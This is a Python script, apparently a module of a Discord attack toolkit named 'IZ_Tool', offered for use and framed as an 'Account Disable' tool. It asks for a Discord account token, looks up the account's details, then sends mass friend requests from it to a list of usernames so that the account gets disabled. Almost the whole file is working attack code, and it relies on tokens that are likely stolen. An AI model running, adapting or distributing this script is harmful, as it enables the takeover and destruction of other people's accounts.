import requests
import os
import os
import requests
from rgbprint import gradient_print
from datetime import datetime

menu = r"""
           __  __                  ____  _            __    __   
          / / / /_______  _____   / __ \(_)________ _/ /_  / /__ 
         / / / / ___/ _ \/ ___/  / / / / / ___/ __ `/ __ \/ / _ \
        / /_/ (__  )  __/ /     / /_/ / (__  ) /_/ / /_/ / /  __/
        \____/____/\___/_/     /_____/_/____/\__,_/_.___/_/\___/ 
                                                         
"""
menu2 = """
[0] Back to main
[1] User Disable
"""

def show_menu():
    gradient_print(menu, menu2, start_color=(0,0,0), end_color=(255,255,255))

def log_with_time(message):
    current_time = datetime.now().strftime("%H:%M:%S")
    print(f"[{current_time}] {message}")


def disable():
    gradient_print(" Enter account token to disable ", start_color=(128,128,128), end_color=(255,255,255))

    gradient_print(" Token: ", start_color=(128,128,128), end_color=(255,255,255))
    usertoken = input()

    headers = {'Authorization': usertoken, 'Content-Type': 'application/json'}
    res = requests.get('https://discord.com/api/v8/users/@me', headers=headers).json()
    print(f"\n [!] User Details: {res['username']}#{res['discriminator']} - ({res['id']}) ")
    gradient_print(" If These Details Are Correct Press Enter! (This Will Start Disabling The Account) ",start_color=(128,128,128), end_color=(255,255,255))

    input()

    print()
    for username in open('tools/users.txt', 'r').read().splitlines():
        try:
            usr = username.split('#')
            r = requests.post('https://discord.com/api/v8/users/@me/relationships', headers=headers, json={'username': usr[0], 'discriminator': usr[1]})
            gradient_print("\t [!] Added! ", start_color=(144,238,144), end_color=(0,100,0))
        except:
            gradient_print("[!] Something Went Wrong!", start_color=(255,102,102), end_color=(139,0,0))

    gradient_print("\n\n [!] Account successfully disable ", start_color=(144,238,144), end_color=(0,100,0))

    return

def main():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        show_menu()
        try:
            gradient_print("┌───( User@IZTool )─/Main ]", start_color=(128, 128, 128), end_color=(255, 255, 255),)
            choice = int(input("└─ $"))
            if choice == 0:
                os.system('python IZ_Tool.py')
                break
            elif choice == 1:
                disable()
            else:
                log_with_time(" [!] Invalid choice  ")
        except ValueError:
            log_with_time(" [!] Please enter a valid number ")
        input("\nPress Enter to return to the main menu... ")

if __name__ == "__main__":
    main()